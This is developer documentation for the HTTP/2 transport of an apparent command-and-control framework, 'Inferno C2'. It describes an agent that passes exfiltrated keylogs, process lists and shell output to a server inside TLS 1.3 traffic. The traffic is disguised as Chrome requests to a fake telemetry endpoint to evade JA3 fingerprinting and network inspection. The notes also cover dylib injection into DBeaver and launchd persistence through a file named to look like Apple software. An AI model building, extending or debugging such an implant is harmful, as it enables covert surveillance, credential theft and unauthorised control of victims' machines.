# HTTP/2 Transport Layer

## Overview

The Inferno C2 framework implements an optional HTTP/2 transport layer that
replaces the default raw TCP (malleable) transport. HTTP/2 provides
TLS 1.3 encryption, protocol-level camouflage (Chrome-like fingerprints), and
better evasion of network-level inspection compared to raw TCP.

When `INFERNO_TRANSPORT=HTTP2` is set, both the agent and server communicate
exclusively over HTTP/2 (h2) over TLS 1.3. The agent initiates all streams as
POST requests to `/api/v2/telemetry` with realistic Chrome 120+ headers,
while the server responds with HTTP 200 on the same stream.

---

## Architecture

```
┌───────────────────────┐         TLS 1.3 + h2         ┌───────────────────────┐
│                       │ ◄─────────────────────────► │                       │
│   Agent (Http2Client) │   POST /api/v2/telemetry    │   Server (Http2Server)│
│                       │   HTTP 200 responses        │                       │
└───────────────────────┘                             └───────────────────────┘
        │                                                        │
        │  ┌─────────────────┐                                   │
        │  │  TlsTransport   │  (wraps OpenSSL)                  │
        │  │  + nghttp2      │                                   │
        │  └─────────────────┘                                   │
        │                                                        │
        │  ┌─────────────────┐                                   │
        │  │  C2Transport    │  (greeting, malleable framing)    │
        │  └─────────────────┘                                   │
```

### Components

| Component | File | Role |
|-----------|------|------|
| `Http2Client` | `client/src/Http2Client.cpp` | Agent-side HTTP/2 transport |
| `Http2Server` | `server/src/network/Http2Server.cpp` | Server-side HTTP/2 listener |
| `TlsTransport` | `common/src/TlsTransport.cpp` | TLS 1.3 wrapper (OpenSSL) |
| `C2Transport` | `common/src/C2Transport.cpp` | Greeting exchange + malleable framing |

---

## Connection Flow

### 1. TLS 1.3 Handshake

Both sides use OpenSSL with TLS 1.3 only (`SSL_CTX_set_min_proto_version` /
`SSL_CTX_set_max_proto_version`). The server presents a certificate loaded
from `server.crt` / `server.key`. The agent uses a Chrome 120+ fingerprint:

- **Cipher suites:** `TLS_AES_128_GCM_SHA256` (primary),
  `TLS_CHACHA20_POLY1305_SHA256`,
  `TLS_AES_256_GCM_SHA384`
- **Groups:** `x25519`, `secp256r1`, `secp384r1`
- **ALPN:** `h2` (primary), `http/1.1` (fallback)

After handshake, ALPN must negotiate `h2` or the connection is rejected.

### 2. HTTP/2 Connection Preface

The agent sends the HTTP/2 connection preface **once** (nghttp2 handles this
automatically on the first `nghttp2_session_send` call):

```
PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n    (24 bytes)
```

**Historical bug:** A manual `sendPreface()` was called before
`nghttp2_session_send`, causing the preface to be sent **twice**. This
corrupted the server's frame parser: the second preface was interpreted
as a malformed frame, silently dropping all subsequent HEADERS and DATA
frames. **Fix:** Removed the manual `sendPreface()` call — nghttp2 emits
the preface automatically.

### 3. SETTINGS Exchange

The agent sends Chrome 120+ SETTINGS immediately after the preface:

| Setting | Value | Source |
|---------|-------|--------|
| `HEADER_TABLE_SIZE` | 65536 | Chrome 120 |
| `ENABLE_PUSH` | 1 | Chrome 120 |
| `MAX_CONCURRENT_STREAMS` | 1000 | Chrome 120 |
| `INITIAL_WINDOW_SIZE` | 6291456 | Chrome 120 |
| `MAX_FRAME_SIZE` | 16384 | Chrome 120 |
| `MAX_HEADER_LIST_SIZE` | 262144 | Chrome 120 |

The server acknowledges with its own SETTINGS and a SETTINGS ACK.

### 4. Greeting Exchange (Malleable Session)

After the HTTP/2 session is established, a cryptographic greeting exchange
establishes the malleable session key:

```
Agent                          Server
  │                              │
  │──── POST /api/v2/telemetry ──►│  (stream N, body = 0x00 magic byte)
  │                              │
  │◄── HTTP 200 (64 bytes) ─────│  (random greeting, derives session key)
  │                              │
  │  Both derive session key:    │
  │  key = deriveSessionKey(greeting)  │
  │                              │
```

Unlike TCP (where the server sends the greeting first), over HTTP/2 **the
agent initiates** by sending a magic byte `0x00` as a POST body. The server
responds with 64 random bytes on the same stream. Both sides derive the
malleable session key from this exchange.

### 5. C2 Communication (Request-Response)

Each C2 message uses a **separate HTTP/2 stream** (odd-numbered, incrementing
by 2):

```
Agent                          Server
  │                              │
  │── stream N: POST body ──────►│  (encrypted malleable packet)
  │◄── stream N: HTTP 200 ──────│  (encrypted response)
  │                              │
  │── stream N+2: POST body ───►│  (next message)
  │◄── stream N+2: HTTP 200 ───│  (next response)
  │                              │
```

Each request is a complete POST with `END_STREAM` (via
`nghttp2_submit_request`). The server responds on the same stream with
`nghttp2_submit_response` and sets `END_STREAM` via the data provider's
`NGHTTP2_DATA_FLAG_EOF` callback. The stream is fully closed after the
response.

**Why separate streams instead of a persistent stream?**

The initial implementation attempted a single long-lived stream (using
`NGHTTP2_DATA_FLAG_NO_END_STREAM`). This caused nghttp2 protocol errors
because the server's callbacks (specifically `on_data_chunk_recv_callback`)
were not being invoked for DATA frames on the persistent stream. The root
cause was a combination of:
1. The duplicate preface corrupting frame parsing
2. Invalid HPACK-encoded header values (wrong length fields)
3. The server using `nghttp2_submit_headers` + `nghttp2_submit_data`
   instead of `nghttp2_submit_response`

After fixing issues 1-3, the separate-stream-per-message approach works
reliably. A persistent stream can be reattempted if needed.

---

## Agent-Side Implementation (`Http2Client`)

### Request Headers

The agent sends realistic Chrome 120+ POST headers:

```http
POST /api/v2/telemetry HTTP/2
:method: POST
:path: /api/v2/telemetry
:scheme: https
:authority: 127.0.0.1
user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...
content-type: application/octet-stream
accept: */*
```

**Historical bug:** The original header definitions had the `name` pointer
used for both `name` and `value` fields of pseudo-headers (`:method`,
`:scheme`, `:authority`), and `namelen`/`valuelen` values were incorrect
(e.g., `:path` namelen was 4 instead of 5). This caused nghttp2 to silently
reject the HEADERS frame with `PROTOCOL_ERROR`. **Fix:** All header name and
value lengths are now computed via `strlen` at initialization time through
a `HeaderBuilder` helper struct.

### Stream Creation

```cpp
m_stream_id = nghttp2_submit_request(m_session, nullptr,
                                     REQUEST_HEADERS, NUM_REQUEST_HEADERS,
                                     &data_provider, nullptr);
```

`nghttp2_submit_request` creates a new client-initiated stream with
`NGHTTP2_FLAG_END_HEADERS` and (since a data provider is present) defers
`END_STREAM` to the DATA frame. The data provider's read callback signals
completion via `NGHTTP2_DATA_FLAG_EOF`.

### Non-Blocking Recv

The agent's TLS socket is **blocking**. nghttp2 processes incoming frames
via `nghttp2_session_mem_recv`. The `recv()` function:

```cpp
for (int attempts = 0; attempts < 500; ++attempts) {
    int rv = nghttp2_session_send(m_session);      // flush pending outbound
    int nread = m_transport->recv(raw, sizeof(raw));
    if (nread > 0) {
        feedData(raw, nread);
        nghttp2_session_send(m_session);            // process inbound
        if (!m_recv_buf.empty()) return data;
    }
    sleep_for(10ms);
}
```

The `nghttp2_session_send` before `recv` is critical — without it, pending
outbound frames (e.g., SETTINGS ACK, partially-written DATA) would never
be flushed, causing a deadlock where both sides wait for each other.

**Historical bug:** The `nghttp2_session_send` call was originally placed
**after** `recv`, meaning outgoing data was only flushed after receiving
incoming data. On blocking sockets this caused a deadlock: the client was
stuck in `SSL_read` while the server was waiting for the client's frames.

---

## Server-Side Implementation (`Http2Server`)

### Listener Architecture

The HTTP/2 server runs on a **separate port** configured via
`INFERNO_HTTP2_PORT` env var (default: disabled). It uses a non-blocking
accept loop polled from the main server thread:

```
Server::run() loop:
  ┌─ select() on TCP + HTTP/2 listen fds (1s timeout)
  │
  ├── TCP: accept + handle via Socket
  │
  ├── HTTP/2: m_http2.poll()
  │    ├── acceptNewClient()     (non-blocking accept)
  │    ├── pollClient() per client:
  │    │    ├── trySslAccept()   (TLS handshake)
  │    │    ├── trySslRead()     (SSL_read + nghttp2 processing)
  │    │    └── trySslWrite()    (flush buffered output)
  │    └── onHttp2Data()         (callback for received data)
  │
  └── Heartbeat: send PING every 5s to all clients
```

### Frame Processing

When `trySslRead` receives data:

1. `SSL_read` → raw bytes
2. `nghttp2_session_mem_recv` → processes frames, calls callbacks:
   - `onBeginHeaders` → records `last_stream_id`
   - `onFrameRecv` → handles SETTINGS ACK
   - `onDataChunkRecv` → accumulates payload in `recv_buf`
3. `nghttp2_session_send` → flushes pending outbound frames
4. `trySslWrite` → writes buffered data to SSL
5. If `recv_buf` has data, calls `m_on_data(client_id, data, len)`

### Response Sending

```cpp
nghttp2_nv headers[] = {
    {(uint8_t*)":status", (uint8_t*)"200", 7, 3, NGHTTP2_NV_FLAG_NONE},
};
nghttp2_submit_response(client.session, stream_id, headers, 1, provider_ptr);
```

`nghttp2_submit_response` correctly formats the server response with
`END_STREAM` on the data frame. This replaced a manual `nghttp2_submit_headers`
+ `nghttp2_submit_data` sequence that caused stream lifecycle issues.

---

## TLS 1.3 Configuration

### Server

| Parameter | Value |
|-----------|-------|
| Min proto | TLS 1.3 |
| Max proto | TLS 1.3 |
| Cert file | `server.crt` (PEM) |
| Key file | `server.key` (PEM) |
| ALPN callback | Selects `h2` from client offer |

### Client (Agent)

| Parameter | Value |
|-----------|-------|
| Ciphers | `TLS_AES_128_GCM_SHA256:...` (Chrome 120 order) |
| Groups | `X25519:P-256:P-384` (Chrome 120 order) |
| ALPN | `h2, http/1.1` |
| Signature | `ecdsa_secp256r1_sha256:...` (Chrome 120 order) |

The client uses a **browser-grade TLS fingerprint** (`ACCEPTABLE_GROUPS` and
signature algorithms match Chrome 120 on macOS) to evade JA3/JA3S
fingerprinting.

---

## Malleable C2 over HTTP/2

Despite the HTTP/2 wrapping, all application-layer payloads use the same
**malleable packet format** as the TCP transport:

```
┌──────┬────────┬──────────┬──────────┬──────────────┐
│ Magic│ Opcode │ Payload  │ Sequence │  HMAC/Sign   │
│ (2B) │  (2B)  │  Length  │  Counter │              │
│      │        │   (2B)   │   (4B)   │              │
├──────┼────────┼──────────┼──────────┼──────────────┤
│ 0xCD │ 0x0006 │ 0x0014   │ 0x0001   │ 16-byte HMAC │
└──────┴────────┴──────────┴──────────┴──────────────┘
```

All C2 data (keylog, process lists, shell output) is encrypted with the
session key before being wrapped in HTTP/2 POST bodies. The server decrypts
and processes via `processHttp2Packet`.

---

## Known Issues

### SSL Error After 1-2 Exchanges

After the initial greeting and one command exchange, the server's
`trySslRead` returns `SSL_ERROR_SSL` (fatal TLS error). The connection
drops and the agent reconnects.

**Likely cause:** The heartbeat PING timer fires every 5 seconds and calls
`sendToHttp2Client` which uses `last_stream_id` to send the response. Since
each exchange uses a new stream, `last_stream_id` points to an already-closed
stream when the heartbeat fires between exchanges. `nghttp2_submit_response`
on a closed stream returns an error, which may put the nghttp2 session into
a bad state, cascading to an SSL protocol error.

**Potential solutions:**
1. Track open streams per client and only send on active streams
2. Implement agent-side periodic polling so the server can piggyback
   responses on client-initiated streams
3. Use a persistent stream (no END_STREAM) for the lifetime of the
   connection, fixing the data chunk callback issue

### Multiple Agents per IP

The wrapper creates multiple agents (shim + DBeaver injection), causing
multiple TCP/HTTP/2 connections from `127.0.0.1`. The server groups clients
by IP, so commands meant for one agent may go to a stale connection.

**Fix applied (TCP):** `sendToTcpClient` now checks `sendPacket` return
value and continues iterating if the send fails.

**Needed for HTTP/2:** `sendToH2Client` has the same pattern — it finds
the first matching client and sends, ignoring failures.

### Stale Persistence

The wrapper creates a launchd plist at
`~/Library/LaunchAgents/com.inferno.agent.plist` and a persistent dylib copy
at `~/.cache/com.apple.amp.itmstransporter.dylib`. These survive reboots and
cause stale agents to reconnect, polluting the agent list.

**Workaround:**
```bash
rm -f ~/Library/LaunchAgents/com.inferno.agent.plist
rm -f ~/.cache/com.apple.amp.itmstransporter.dylib
```

---

## Debugging Tips

### Enable nghttp2 debug logging

```bash
export INFERNO_HTTP2_DEBUG=1
./build/inferno_server
```

### Check HTTP/2 frames with Wireshark

```bash
# Capture loopback traffic on port 8443
sudo tcpdump -i lo0 -w http2.pcap port 8443
```

Then open `http2.pcap` in Wireshark with TLS keys from `server.key`:

```bash
# Generate SSL key log (requires OpenSSL patch or environment variable)
export SSLKEYLOGFILE=/tmp/sslkeys.log
```

### Test TCP transport first

When debugging HTTP/2 issues, verify the agent-server pipeline works over
TCP first:

```bash
export INFERNO_TRANSPORT=TCP
export INFERNO_SERVER_PORT=4242
```

---

## Build Configuration

HTTP/2 support requires `libnghttp2` (installed via Homebrew on macOS):

```bash
brew install nghttp2
```

CMake automatically detects nghttp2 and enables HTTP/2 in the client, server,
and agent dylib targets:

```cmake
if(NGHTTP2_FOUND)
    target_compile_definitions(inferno_agent_dylib PRIVATE INFERNO_HAVE_NGHTTP2)
    target_sources(inferno_agent_dylib PRIVATE client/src/Http2Client.cpp)
    target_include_directories(inferno_agent_dylib PRIVATE ${NGHTTP2_INCLUDE_DIR})
endif()
```

**Historical bug:** The `inferno_agent_dylib` target (which produces
`libinferno_agent.dylib` for injection) was missing `INFERNO_HAVE_NGHTTP2` and
`Http2Client.cpp`. The agent binary (`inferno_client`) had them, but the dylib
did not, so injected agents always fell back to TCP. **Fix:** Added
conditional HTTP/2 support to the dylib target matching the client target.

---

## Files Reference

| File | Purpose |
|------|---------|
| `client/include/Http2Client.hpp` | Agent HTTP/2 class declaration |
| `client/src/Http2Client.cpp` | Agent HTTP/2 implementation |
| `client/src/Http2Client.hpp` | Agent HTTP/2 header |
| `server/include/network/Http2Server.hpp` | Server HTTP/2 class declaration |
| `server/src/network/Http2Server.cpp` | Server HTTP/2 implementation |
| `server/src/network/server.cpp` | Main server (HTTP/2 integration) |
| `common/include/TlsTransport.hpp` | TLS transport wrapper |
| `common/src/TlsTransport.cpp` | TLS transport implementation |
| `common/src/C2Transport.cpp` | Greeting + malleable framing |
